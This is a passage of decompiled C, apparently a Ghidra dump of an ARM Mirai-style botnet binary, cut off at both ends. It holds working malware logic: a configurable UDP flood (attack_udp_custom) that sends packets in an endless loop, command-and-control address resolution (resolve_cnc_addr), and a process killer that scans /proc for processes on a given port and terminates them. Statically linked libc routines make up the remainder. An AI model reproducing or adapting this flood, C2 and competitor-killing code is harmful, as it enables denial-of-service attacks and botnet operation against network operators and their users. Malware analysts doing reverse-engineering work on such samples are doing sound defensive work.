          sendto(__fd,__buf,iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 000145a4 ----

void attack_udp_custom(size_t param_1,sockaddr *param_2,uint param_3,undefined4 param_4)

{
  int *piVar1;
  undefined4 *puVar2;
  char cVar3;
  ushort uVar4;
  undefined4 *puVar5;
  int *piVar6;
  uint uVar7;
  uint uVar8;
  char *__buf;
  uint uVar9;
  char *__s;
  uint uVar10;
  undefined4 uVar11;
  size_t sVar12;
  void *pvVar13;
  int __fd;
  int extraout_r1;
  int extraout_r1_00;
  char *__buf_00;
  int extraout_r1_01;
  uint uVar14;
  ushort uVar15;
  int *piVar16;
  int iVar17;
  undefined4 *puVar18;
  sockaddr local_38;
  
  puVar5 = (undefined4 *)calloc(param_1,4);
  piVar6 = (int *)calloc(param_1,4);
  uVar7 = attack_get_opt_int(param_3,param_4,7,DAT_00014948);
  uVar8 = attack_get_opt_int(param_3,param_4,6,DAT_00014948);
  uVar7 = uVar7 & 0xffff;
  __buf = (char *)attack_get_opt_int(param_3,param_4,0,0x200);
  uVar14 = uVar8 & 0xffff;
  uVar9 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar4 = attack_get_opt_int(param_3,param_4,0x1c,1);
  cVar3 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (uVar14 != DAT_00014948) {
    param_3 = (uVar8 << 0x10) >> 0x18;
  }
  if (uVar14 != DAT_00014948) {
    uVar15 = (ushort)param_3 | (ushort)(uVar14 << 8);
  }
  else {
    uVar11 = rand_next();
    __aeabi_uidivmod(uVar11,DAT_0001494c);
    uVar15 = (ushort)(byte)((uint)((extraout_r1 + 0x400) * 0x10000) >> 0x18) |
             (short)(extraout_r1 + 0x400) * 0x100;
  }
  if (__s == (char *)0x0) {
    if ((uVar9 & 0xffff) == 1 && uVar4 == 1) {
      uVar14 = (int)__buf << 0x10;
    }
    else {
      uVar11 = rand_next();
      __aeabi_uidivmod(uVar11,(uint)uVar4 - (uVar9 & 0xffff));
      uVar14 = ((uVar9 & 0xffff) + extraout_r1_00) * 0x10000;
    }
  }
  else {
    sVar12 = strlen(__s);
    uVar14 = sVar12 << 0x10;
  }
  uVar14 = uVar14 >> 0x10;
  for (iVar17 = 0; iVar17 < (int)param_1; iVar17 = iVar17 + 1) {
    pvVar13 = calloc(DAT_00014948,1);
    puVar5[iVar17] = pvVar13;
    uVar4 = (ushort)(uVar7 >> 8) | (ushort)(uVar7 << 8);
    if (uVar7 == DAT_00014948) {
      uVar11 = rand_next();
      __aeabi_uidivmod(uVar11,DAT_00014950);
      uVar4 = (ushort)(byte)((uint)((extraout_r1_01 + 10000) * 0x10000) >> 0x18) |
              (short)(extraout_r1_01 + 10000) * 0x100;
    }
    *(ushort *)param_2->sa_data = uVar4;
    __fd = socket(2,2,0x11);
    piVar6[iVar17] = __fd;
    if (__fd == -1) {
      return;
    }
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar15;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar11._0_2_ = param_2[1].sa_family;
      uVar11._2_1_ = param_2[1].sa_data[0];
      uVar11._3_1_ = param_2[1].sa_data[1];
      __buf = (char *)__bswapsi2(uVar11);
      uVar8 = rand_next();
      uVar11 = __bswapsi2(__buf + (uVar8 >> (uint)(byte)param_2[1].sa_data[2]));
      *(undefined4 *)(param_2->sa_data + 2) = uVar11;
    }
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  uVar10 = uVar10 & 0xff;
  piVar1 = piVar6;
  puVar2 = puVar5;
  do {
    do {
      puVar18 = puVar2;
      piVar16 = piVar1;
      piVar1 = piVar6;
      puVar2 = puVar5;
    } while (piVar16 == piVar6 + param_1);
    if (__s == (char *)0x0) {
      __buf = (char *)*puVar18;
      if (cVar3 != '\0') {
        rand_str(__buf,uVar14);
      }
      __buf_00 = __buf;
      if (uVar10 == 0) goto LAB_000147c4;
      for (uVar7 = 0; (int)uVar7 < (int)uVar10; uVar7 = uVar7 + 1) {
        send(*piVar16,__buf,uVar14,0x4000);
      }
    }
    else {
      sVar12 = strlen(__s);
      if (uVar10 != 0) {
        uVar7 = 0;
        __buf = (char *)(sVar12 << 0x10);
      }
      uVar14 = sVar12 & 0xffff;
      __buf_00 = __s;
      if (uVar10 != 0) {
        __buf = (char *)((uint)__buf >> 0x10);
        for (; (int)uVar7 < (int)uVar10; uVar7 = uVar7 + 1) {
          send(*piVar16,__s,(size_t)__buf,0x4000);
        }
      }
      else {
LAB_000147c4:
        send(*piVar16,__buf_00,uVar14,0x4000);
      }
    }
    piVar1 = piVar16 + 1;
    puVar2 = puVar18 + 1;
  } while( true );
}

// ---- huawei_kill @ 00014954 ----

void huawei_kill(void)

{
  kill(*(__pid_t *)((int)&DAT_00014964 + DAT_00014964),9);
  return;
}

// ---- teardown_connection @ 000149a0 ----

void teardown_connection(void)

{
  if (*(int *)(DAT_000149d4 + 0x149b0) != -1) {
    close(*(int *)(DAT_000149d4 + 0x149b0));
  }
  *(undefined4 *)(DAT_000149d8 + 0x149c8) = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 000149dc ----

void resolve_cnc_addr(undefined4 param_1,in_addr_t param_2)

{
  char *__cp;
  int iVar1;
  undefined1 *puVar2;
  undefined4 uVar3;
  int extraout_r1;
  int iVar4;
  int iVar5;
  in_addr local_14;
  
  local_14.s_addr = param_2;
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar4 = DAT_00014a88 + 0x14a04;
  iVar1 = inet_aton(__cp,&local_14);
  if (iVar1 == 0) {
    puVar2 = (undefined1 *)resolv_lookup(__cp);
    table_lock_val(1);
    if (puVar2 != (undefined1 *)0x0) {
      iVar5 = *(int *)(puVar2 + 4);
      uVar3 = rand_next();
      __aeabi_uidivmod(uVar3,*puVar2);
      iVar1 = *(int *)(iVar4 + DAT_00014a8c);
      *(undefined4 *)(iVar1 + 4) = *(undefined4 *)(iVar5 + extraout_r1 * 4);
      resolv_entries_free(puVar2);
      *(short *)(iVar1 + 2) = (short)DAT_00014a90;
    }
  }
  else {
    iVar1 = *(int *)(iVar4 + DAT_00014a8c);
    *(in_addr_t *)(iVar1 + 4) = local_14.s_addr;
    *(short *)(iVar1 + 2) = (short)DAT_00014a90;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 00014eb0 ----

void nvr_scanner_kill(void)

{
  kill(*(__pid_t *)((int)&DAT_00014ec0 + DAT_00014ec0),9);
  return;
}

// ---- killer_kill_by_port @ 00015704 ----

int killer_kill_by_port(uint param_1)

{
  byte bVar1;
  size_t sVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  DIR *__dirp;
  undefined4 uVar7;
  ssize_t sVar8;
  DIR *__dirp_00;
  dirent64 *pdVar9;
  __pid_t __pid;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  int iVar13;
  int iVar14;
  uint uVar15;
  byte *pbVar16;
  char acStack_224c [16];
  undefined2 local_223c;
  undefined2 local_223a;
  undefined1 local_2238;
  byte abStack_222c [516];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  memset(acStack_2028,0,0x1000);
  memset(acStack_1028,0,0x1000);
  memset(abStack_222c,0,DAT_00015bc4);
  memset(acStack_224c,0,0x10);
  util_itoa((param_1 >> 8 | param_1 << 8) & 0xffff,0x10,&local_223c);
  sVar2 = util_strlen((char *)&local_223c);
  if (sVar2 == 2) {
    local_223a = local_223c;
    local_2238 = 0;
    local_223c = (undefined2)DAT_00015bc8;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar3 = open64((char *)(DAT_00015bcc + 0x157d4),0);
  if (iVar3 != -1) {
    do {
      do {
        do {
          do {
            iVar5 = util_fdgets(abStack_222c,0x200,iVar3);
            if (iVar5 == 0) goto LAB_00015934;
            iVar5 = 0;
            pbVar11 = abStack_222c;
            while( true ) {
              bVar1 = *pbVar11;
              if (bVar1 == 0 || bVar1 == 0x3a) break;
              iVar5 = iVar5 + 1;
              pbVar11 = pbVar11 + 1;
            }
          } while (bVar1 == 0);
          iVar14 = iVar5 + 2;
          do {
            iVar13 = iVar14;
            bVar1 = abStack_222c[iVar13];
            uVar15 = bVar1 & 0xdf;
            iVar14 = iVar13 + 1;
          } while ((bVar1 & 0xdf) != 0);
          abStack_222c[iVar13] = (byte)uVar15;
          pbVar11 = abStack_222c + iVar5 + 2;
          sVar2 = util_strlen((char *)pbVar11);
          iVar5 = util_stristr(pbVar11,sVar2,&local_223c);
        } while (iVar5 == -1);
        uVar4 = uVar15;
        uVar12 = uVar15;
        pbVar11 = abStack_222c + iVar14;
        do {
          while( true ) {
            do {
              while( true ) {
                pbVar16 = pbVar11;
                pbVar11 = pbVar16 + 1;
                bVar1 = *pbVar11;
                iVar14 = iVar14 + 1;
                if (bVar1 == 0) goto LAB_00015880;
                if (bVar1 != 9 && bVar1 != 0x20) break;
                uVar4 = 1;
              }
              uVar10 = 0;
            } while (uVar4 != 1);
            uVar15 = uVar15 + 1;
            uVar4 = uVar10;
            if (uVar15 != 1) break;
            if (pbVar16[2] == 0x41) {
              uVar12 = 1;
            }
          }
        } while (uVar15 != 7);
LAB_00015880:
        iVar5 = iVar14;
      } while (uVar12 == 0);
      for (; bVar1 = abStack_222c[iVar5], (bVar1 & 0xdf) != 0; iVar5 = iVar5 + 1) {
      }
      pbVar11 = abStack_222c + iVar14;
      abStack_222c[iVar5] = bVar1 & 0xdf;
      sVar2 = util_strlen((char *)pbVar11);
    } while (0xf < (int)sVar2);
    util_strcpy(acStack_224c,pbVar11);
LAB_00015934:
    close(iVar3);
    sVar2 = util_strlen(acStack_224c);
    if (sVar2 != 0) {
      pcVar6 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar6);
      if (__dirp == (DIR *)0x0) {
        iVar3 = 0;
      }
      else {
        iVar3 = 0;
        iVar5 = DAT_00015bd0 + 0x15998;
        while ((pdVar9 = readdir64(__dirp), pdVar9 != (dirent64 *)0x0 && (iVar3 == 0))) {
          if ((byte)pdVar9->d_name[0] - 0x30 < 10) {
            uVar7 = table_retrieve_val(0xc,0);
            pcVar6 = pdVar9->d_name;
            util_strcpy(acStack_2028,uVar7);
            sVar2 = util_strlen(acStack_2028);
            util_strcpy(acStack_2028 + sVar2,pcVar6);
            sVar2 = util_strlen(acStack_2028);
            uVar7 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_2028 + sVar2,uVar7);
            sVar8 = readlink(acStack_2028,acStack_1028,0x1000);
            if (sVar8 != -1) {
              uVar7 = table_retrieve_val(0xc,0);
              util_strcpy(acStack_2028,uVar7);
              sVar2 = util_strlen(acStack_2028);
              util_strcpy(acStack_2028 + sVar2,pcVar6);
              sVar2 = util_strlen(acStack_2028);
              uVar7 = table_retrieve_val(0xe,0);
              util_strcpy(acStack_2028 + sVar2,uVar7);
              __dirp_00 = opendir(acStack_2028);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar9 = readdir64(__dirp_00), pdVar9 != (dirent64 *)0x0 && (iVar3 == 0))) {
                  util_zero(acStack_1028,0x1000);
                  uVar7 = table_retrieve_val(0xc,0);
                  util_strcpy(acStack_2028,uVar7);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,pcVar6);
                  sVar2 = util_strlen(acStack_2028);
                  uVar7 = table_retrieve_val(0xe,0);
                  util_strcpy(acStack_2028 + sVar2,uVar7);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,iVar5);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,pdVar9->d_name);
                  sVar8 = readlink(acStack_2028,acStack_1028,0x1000);
                  if (sVar8 != -1) {
                    sVar2 = util_strlen(acStack_1028);
                    iVar14 = util_stristr(acStack_1028,sVar2,acStack_224c);
                    if (iVar14 != -1) {
                      __pid = util_atoi(pcVar6,10);
                      kill(__pid,9);
                      iVar3 = 1;
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return iVar3;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return 0;
}

// ---- kill @ 00016eb0 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  
  software_interrupt(0);
  if ((uint)__pid < 0xfffff000) {
    return __pid;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __abort_fork_reset_child @ 00016fa8 ----

void __abort_fork_reset_child(void)

{
  pthread_rwlock_init((pthread_rwlock_t *)((int)&DAT_00016fb8 + DAT_00016fb8),
                      (pthread_rwlockattr_t *)0x0);
  return;
}

// ---- __isoc23_strtol @ 00018258 ----

void __isoc23_strtol(undefined4 param_1)

{
  undefined4 extraout_r2;
  int extraout_r3;
  undefined8 uVar1;
  
  uVar1 = __aeabi_read_tp();
  ____strtol_l_internal
            (param_1,(int)((ulonglong)uVar1 >> 0x20),extraout_r2,0,1,
             *(undefined4 *)((int)uVar1 + extraout_r3));
  return;
}

// ---- __isoc23_strtol_l @ 000188c8 ----

void __isoc23_strtol_l(void)

{
  ____strtol_l_internal();
  return;
}

// ---- __pthread_kill_implementation.constprop.0 @ 00019284 ----

int __pthread_kill_implementation_constprop_0(undefined1 *param_1)

{
  int iVar1;
  undefined1 *puVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined4 extraout_r1;
  int *piVar7;
  int *extraout_r2;
  uint uVar8;
  uint *extraout_r3;
  int *piVar9;
  bool bVar10;
  undefined1 auStack_2c [8];
  uint local_24;
  
  iVar1 = __aeabi_read_tp();
  puVar2 = (undefined1 *)(iVar1 + -0x4e0);
  local_24 = *extraout_r3;
  if (param_1 == puVar2) {
    software_interrupt(0);
    uVar5 = getpid();
    software_interrupt(0);
    if (uVar5 < 0xfffff001) {
      iVar1 = 0;
    }
    else {
      iVar1 = -uVar5;
    }
    goto LAB_00019370;
  }
  puVar2 = auStack_2c;
  software_interrupt(0);
  piVar9 = (int *)(param_1 + 0x4c4);
  uVar6 = 1;
  piVar7 = piVar9;
  do {
    iVar1 = *piVar7;
    bVar10 = true;
    if (iVar1 != 0) goto LAB_00019318;
    (*(code *)&SUB_ffff0fc0)(0,uVar6);
    uVar6 = extraout_r1;
    piVar7 = extraout_r2;
  } while (!bVar10);
  iVar1 = 0;
LAB_00019318:
  if (iVar1 != 0) {
    __lll_lock_wait_private(piVar9);
  }
  if (param_1[0x4c1] == '\0') {
    uVar5 = getpid();
    software_interrupt(0);
    if (uVar5 < 0xfffff001) goto LAB_0001932c;
    iVar1 = -uVar5;
  }
  else {
LAB_0001932c:
    iVar1 = 0;
  }
  iVar4 = *(int *)(param_1 + 0x4c4);
  do {
    iVar3 = iVar4;
    iVar4 = __sync_val_compare_and_swap_4(piVar9,iVar3,0);
  } while (iVar4 != iVar3);
  if (1 < iVar3) {
    __lll_lock_wake_private(piVar9);
  }
  uVar5 = 2;
  software_interrupt(0);
LAB_00019370:
  uVar8 = local_24 ^ **(uint **)(DAT_00019420 + 0x19380 + DAT_00019418);
  if (uVar8 == 0) {
    return iVar1;
  }
  __stack_chk_fail(uVar5,puVar2,uVar8,0);
}

// ---- __pthread_kill_internal @ 00019458 ----

int __pthread_kill_internal(undefined1 *param_1)

{
  int iVar1;
  undefined1 *puVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined4 extraout_r1;
  int *piVar7;
  int *extraout_r2;
  uint uVar8;
  uint *extraout_r3;
  int *piVar9;
  bool bVar10;
  undefined1 auStack_2c [8];
  uint uStack_24;
  
  iVar1 = __aeabi_read_tp();
  puVar2 = (undefined1 *)(iVar1 + -0x4e0);
  uStack_24 = *extraout_r3;
  if (param_1 == puVar2) {
    software_interrupt(0);
    uVar5 = getpid();
    software_interrupt(0);
    if (uVar5 < 0xfffff001) {
      iVar1 = 0;
    }
    else {
      iVar1 = -uVar5;
    }
    goto LAB_00019370;
  }
  puVar2 = auStack_2c;
  software_interrupt(0);
  piVar9 = (int *)(param_1 + 0x4c4);
  uVar6 = 1;
  piVar7 = piVar9;
  do {
    iVar1 = *piVar7;
    bVar10 = true;
    if (iVar1 != 0) goto LAB_00019318;
    (*(code *)&SUB_ffff0fc0)(0,uVar6);
    uVar6 = extraout_r1;
    piVar7 = extraout_r2;
  } while (!bVar10);
  iVar1 = 0;
LAB_00019318:
  if (iVar1 != 0) {
    __lll_lock_wait_private(piVar9);
  }
  if (param_1[0x4c1] == '\0') {
    uVar5 = getpid();
    software_interrupt(0);
    if (uVar5 < 0xfffff001) goto LAB_0001932c;
    iVar1 = -uVar5;
  }
  else {
LAB_0001932c:
    iVar1 = 0;
  }
  iVar4 = *(int *)(param_1 + 0x4c4);
  do {
    iVar3 = iVar4;
    iVar4 = __sync_val_compare_and_swap_4(piVar9,iVar3,0);
  } while (iVar4 != iVar3);
  if (1 < iVar3) {
    __lll_lock_wake_private(piVar9);
  }
  uVar5 = 2;
  software_interrupt(0);
LAB_00019370:
  uVar8 = uStack_24 ^ **(uint **)(DAT_00019420 + 0x19380 + DAT_00019418);
  if (uVar8 == 0) {
    return iVar1;
  }
  __stack_chk_fail(uVar5,puVar2,uVar8,0);
}

// ---- pthread_kill @ 0001945c ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- __malloc_fork_lock_parent @ 0001ee30 ----

void __malloc_fork_lock_parent(void)

{
  undefined4 uVar1;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int *piVar2;
  int *extraout_r2;
  int *piVar3;
  int *extraout_r2_00;
  int iVar4;
  bool bVar5;
  
  if (*(char *)(DAT_0001eef8 + 0x1ee41) == '\0') {
    return;
  }
  piVar2 = (int *)(DAT_0001eef8 + 0x1ee5c);
  uVar1 = 1;
  do {
    iVar4 = *piVar2;
    bVar5 = true;
    if (iVar4 != 0) goto LAB_0001ee7c;
    (*(code *)&SUB_ffff0fc0)(0,uVar1);
    uVar1 = extraout_r1;
    piVar2 = extraout_r2;
  } while (!bVar5);
  iVar4 = 0;
LAB_0001ee7c:
  if (iVar4 != 0) {
    __lll_lock_wait_private(piVar2);
  }
  piVar3 = (int *)(DAT_0001eefc + 0x1ee90);
  piVar2 = piVar3;
  do {
    uVar1 = 1;
    do {
      iVar4 = *piVar2;
      bVar5 = true;
      if (iVar4 != 0) goto LAB_0001eebc;
      (*(code *)&SUB_ffff0fc0)(0,uVar1);
      uVar1 = extraout_r1_00;
      piVar2 = extraout_r2_00;
    } while (!bVar5);
    iVar4 = 0;
LAB_0001eebc:
    if (iVar4 != 0) {
      __lll_lock_wait_private(piVar2);
    }
    piVar2 = (int *)piVar2[0x111];
    if (piVar2 == piVar3) {
      return;
    }
  } while( true );
}

// ---- __malloc_fork_unlock_parent @ 0001ef00 ----

void __malloc_fork_unlock_parent(void)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (*(char *)(DAT_0001efa8 + 0x1ef11) == '\0') {
    return;
  }
  piVar3 = (int *)(DAT_0001efac + 0x1ef24);
  piVar4 = piVar3;
  do {
    iVar1 = *piVar4;
    do {
      iVar2 = iVar1;
      iVar1 = __sync_val_compare_and_swap_4(piVar4,iVar2,0);
    } while (iVar1 != iVar2);
    if (1 < iVar2) {
      __lll_lock_wake_private(piVar4);
    }
    piVar4 = (int *)piVar4[0x111];
  } while (piVar4 != piVar3);
  piVar4 = (int *)(DAT_0001efb0 + 0x1ef84);
  iVar1 = *piVar4;
  do {
    iVar2 = iVar1;
    iVar1 = __sync_val_compare_and_swap_4(piVar4,iVar2,0);
  } while (iVar1 != iVar2);
  if (iVar2 < 2) {
    return;
  }
  __lll_lock_wake_private(__malloc_fork_unlock_child + DAT_0001efb4);
  return;
}

// ---- __malloc_fork_unlock_child @ 0001efb8 ----

void __malloc_fork_unlock_child(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int extraout_r2;
  int extraout_r3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  undefined8 uVar7;
  
  if (*(char *)(DAT_0001f054 + 0x1efc9) != '\0') {
    uVar7 = __aeabi_read_tp(param_1,0,DAT_0001f058);
    puVar5 = (undefined4 *)((ulonglong)uVar7 >> 0x20);
    *(undefined4 **)(extraout_r3 + 0x18) = puVar5;
    iVar1 = DAT_0001f05c;
    puVar6 = *(undefined4 **)((int)uVar7 + *(int *)(extraout_r2 + 0x1efe8) + 4);
    if (puVar6 != puVar5) {
      puVar6[0x113] = 1;
    }
    iVar2 = DAT_0001f064;
    puVar4 = (undefined4 *)(DAT_0001f060 + 0x1f00c);
    iVar3 = iVar1 + 0x1f010;
    *(undefined4 *)(iVar1 + 0x1f024) = 0;
    puVar5 = puVar4;
    do {
      if (puVar6 != puVar5) {
        iVar3 = *(int *)(iVar2 + 0x1f02c);
      }
      *puVar5 = 0;
      if (puVar6 != puVar5) {
        puVar5[0x113] = 0;
        puVar5[0x112] = iVar3;
        *(undefined4 **)(iVar2 + 0x1f02c) = puVar5;
      }
      puVar5 = (undefined4 *)puVar5[0x111];
    } while (puVar5 != puVar4);
    *(undefined4 *)(malloc + DAT_0001f068 + 4) = 0;
    return;
  }
  return;
}

// ---- fork @ 000232bc ----
__pid_t fork(void)

{
  char cVar1;
  bool bVar2;
  undefined1 *puVar3;
  int iVar4;
  undefined1 *puVar5;
  uint *puVar6;
  undefined4 in_r1;
  undefined4 uVar7;
  int iVar8;
  undefined4 *puVar9;
  int *piVar10;
  undefined4 *puVar11;
  uint uVar12;
  int *piVar13;
  int *extraout_r3;
  int extraout_r3_00;
  int extraout_r3_01;
  int extraout_r3_02;
  int extraout_r3_03;
  int *piVar14;
  int *piVar15;
  int iVar16;
  undefined4 uVar17;
  int *piVar18;
  int *piVar19;
  undefined8 uVar20;
  undefined1 auStack_b0 [132];
  int local_2c;
  
  cVar1 = *(char *)(DAT_0002389c + 0x232cc);
  bVar2 = cVar1 == '\0';
  local_2c = **(int **)(DAT_000238a0 + 0x232dc + DAT_000238a4);
  uVar20 = __run_prefork_handlers(bVar2,in_r1,DAT_000238a0 + 0x232dc,0);
  uVar7 = (undefined4)((ulonglong)uVar20 >> 0x20);
  puVar3 = (undefined1 *)uVar20;
  iVar16 = DAT_000238a8 + 0x2330c;
  if (cVar1 == '\0') {
    puVar5 = puVar3;
    if (*(int *)(iVar16 + DAT_000238d0) != 0) {
      puVar5 = auStack_b0;
    }
    _IO_proc_file_chain_lock(puVar5);
    _IO_list_lock();
    if (*(int *)(iVar16 + DAT_000238d4) == 0) {
      iVar4 = _Fork();
      if (iVar4 != 0) {
        iVar8 = __aeabi_read_tp();
        uVar17 = *(undefined4 *)(iVar8 + *(int *)(extraout_r3_03 + 0x237f4));
        goto LAB_000237a0;
      }
      iVar4 = *(int *)(DAT_0002390c + 0x236f4);
    }
    else {
      __malloc_fork_lock_parent();
      iVar4 = _Fork();
      if (iVar4 != 0) {
        iVar8 = __aeabi_read_tp();
        uVar17 = *(undefined4 *)(iVar8 + *(int *)(extraout_r3_02 + 0x237a0));
LAB_000237a0:
        if (*(int *)(iVar16 + DAT_00023914) != 0) {
          __malloc_fork_unlock_parent();
        }
        _IO_list_unlock();
        _IO_proc_file_chain_unlock();
        goto LAB_00023680;
      }
      iVar4 = *(int *)(DAT_000238d8 + 0x2357c);
    }
    *(int *)(DAT_000238dc + 0x23590) = iVar4 + 4;
    iVar4 = DAT_000238e4;
    *(undefined4 *)(DAT_000238e0 + 0x235a0) = 1;
    puVar9 = *(undefined4 **)(iVar16 + iVar4);
    puVar11 = (undefined4 *)(DAT_000238e8 + 0x235b8);
    *puVar9 = 0;
    *puVar11 = 0;
    if (*(int *)(iVar16 + DAT_000238f4) != 0) {
      __getrandom_fork_subprocess(puVar9);
    }
    if (*(int *)(iVar16 + DAT_000238f8) != 0) {
      __abort_fork_reset_child();
    }
    if (*(int *)(iVar16 + DAT_000238fc) != 0) {
      __malloc_fork_unlock_child();
    }
    for (iVar4 = _IO_iter_begin(); iVar8 = _IO_iter_end(), iVar4 != iVar8;
        iVar4 = _IO_iter_next(iVar4)) {
      puVar6 = (uint *)_IO_iter_file(iVar4);
      if ((*puVar6 & 0x8000) == 0) {
        iVar8 = _IO_iter_file(iVar4);
        puVar9 = *(undefined4 **)(iVar8 + 0x48);
        *puVar9 = 0;
        puVar9[1] = 0;
        puVar9[2] = 0;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
  }
  else {
    iVar4 = _Fork();
    if (iVar4 != 0) {
      iVar16 = __aeabi_read_tp();
      uVar17 = *(undefined4 *)(iVar16 + *(int *)(extraout_r3_00 + 0x23680));
LAB_00023680:
      __run_postfork_handlers(2,bVar2,puVar3,uVar7);
      if (iVar4 < 0) {
        iVar16 = __aeabi_read_tp();
        *(undefined4 *)(iVar16 + *(int *)(extraout_r3_01 + 0x236ac)) = uVar17;
      }
      goto LAB_000236ac;
    }
    *(int *)(DAT_000238ac + 0x2332c) = *(int *)(DAT_000238ac + 0x2332c) + 4;
  }
  iVar4 = DAT_000238b4;
  puVar9 = *(undefined4 **)(iVar16 + DAT_000238b0);
  *puVar9 = 0;
  puVar9[1] = 0;
  puVar9[2] = 0;
  puVar9[4] = 0;
  puVar9[5] = 0;
  puVar9[3] = 1;
  puVar9 = *(undefined4 **)(iVar16 + iVar4);
  *puVar9 = 0;
  puVar9[1] = 0;
  puVar9[2] = 0;
  puVar9[4] = 0;
  puVar9[5] = 0;
  iVar4 = DAT_000238b8;
  puVar9[3] = 1;
  uVar20 = __aeabi_read_tp(1,*(undefined4 *)(iVar16 + iVar4));
  puVar6 = (uint *)((ulonglong)uVar20 >> 0x20);
  iVar4 = (int)uVar20;
  uVar12 = *puVar6;
  if (uVar12 == 0) {
    piVar13 = *(int **)(iVar16 + DAT_000238bc);
    piVar14 = (int *)*piVar13;
  }
  else {
    piVar15 = (int *)(uVar12 & 0xfffffffe);
    if ((uVar12 & 1) == 0) {
      iVar8 = *piVar15;
      piVar15 = (int *)piVar15[1];
      *(int **)(iVar8 + 4) = piVar15;
      *piVar15 = iVar8;
      piVar13 = *(int **)(iVar16 + DAT_000238bc);
      piVar14 = (int *)*piVar13;
    }
    else {
      piVar13 = *(int **)(iVar16 + DAT_000238bc);
      piVar14 = (int *)*piVar13;
      piVar18 = (int *)piVar14[1];
      piVar10 = piVar13;
      piVar19 = piVar14;
      if (piVar18 == piVar13) {
        piVar10 = *(int **)(iVar16 + DAT_000238cc);
        piVar19 = (int *)*piVar10;
        piVar18 = (int *)piVar19[1];
        if (piVar18 == piVar10) goto LAB_000237d8;
      }
      if (piVar15 != piVar18) {
        __libc_assert_fail(DAT_00023928 + 0x23894,DAT_00023924 + 0x23890,0x55,DAT_00023920 + 0x2388c
                          );
      }
      *piVar15 = (int)piVar19;
      piVar15[1] = (int)piVar10;
      *piVar10 = (int)piVar15;
      piVar14 = (int *)*piVar13;
    }
LAB_000237d8:
    *puVar6 = 0;
  }
  if (piVar14 == piVar13) {
    piVar14 = *(int **)(iVar16 + DAT_000238c8);
    piVar15 = (int *)*piVar14;
    if (piVar15 != piVar14) goto LAB_0002343c;
  }
  else {
    do {
      iVar8 = DAT_000238c0;
      if ((int *)(iVar4 + -0x4e0) != piVar14 + -0x18) {
        piVar14[2] = 0;
        **(int **)(iVar16 + iVar8) = piVar14[0x91] + **(int **)(iVar16 + iVar8);
        if ((char)piVar14[0x6a] != '\0') {
          piVar15 = piVar14 + 0x4a;
          memset(piVar14 + 10,0,0x100);
          *(undefined1 *)(piVar14 + 0x6a) = 0;
          do {
            piVar15 = piVar15 + 1;
            if ((void *)*piVar15 != (void *)0x0) {
              memset((void *)*piVar15,0,0x100);
              *(undefined1 *)(piVar14 + 0x6a) = 1;
            }
          } while (piVar14 + 0x69 != piVar15);
        }
        if (*(int *)(iVar16 + DAT_000238c4) != 0) {
          __getrandom_reset_state(piVar14 + -0x18);
        }
      }
      piVar14 = (int *)*piVar14;
    } while (piVar14 != piVar13);
    piVar14 = *(int **)(iVar16 + DAT_000238c8);
    piVar15 = (int *)*piVar14;
    if (piVar15 != piVar14) {
LAB_0002343c:
      iVar8 = *(int *)(iVar16 + DAT_000238c4);
      do {
        if ((int *)(iVar4 + -0x4e0) != piVar15 + -0x18 && iVar8 != 0) {
          __getrandom_reset_state();
        }
        piVar15 = (int *)*piVar15;
      } while (piVar15 != piVar14);
    }
    if ((int *)*piVar13 != piVar13) {
      piVar10 = *(int **)(iVar16 + DAT_000238cc);
      ((int *)*piVar13)[1] = (int)piVar10;
      iVar16 = *piVar10;
      piVar15 = (int *)piVar13[1];
      *piVar15 = iVar16;
      *(int **)(iVar16 + 4) = piVar15;
      *piVar10 = *piVar13;
    }
  }
  cVar1 = *(char *)(iVar4 + -0x2d6);
  iVar16 = *(int *)(iVar4 + -0x480);
  piVar15 = *(int **)(iVar4 + -0x47c);
  *(int **)(iVar16 + 4) = piVar15;
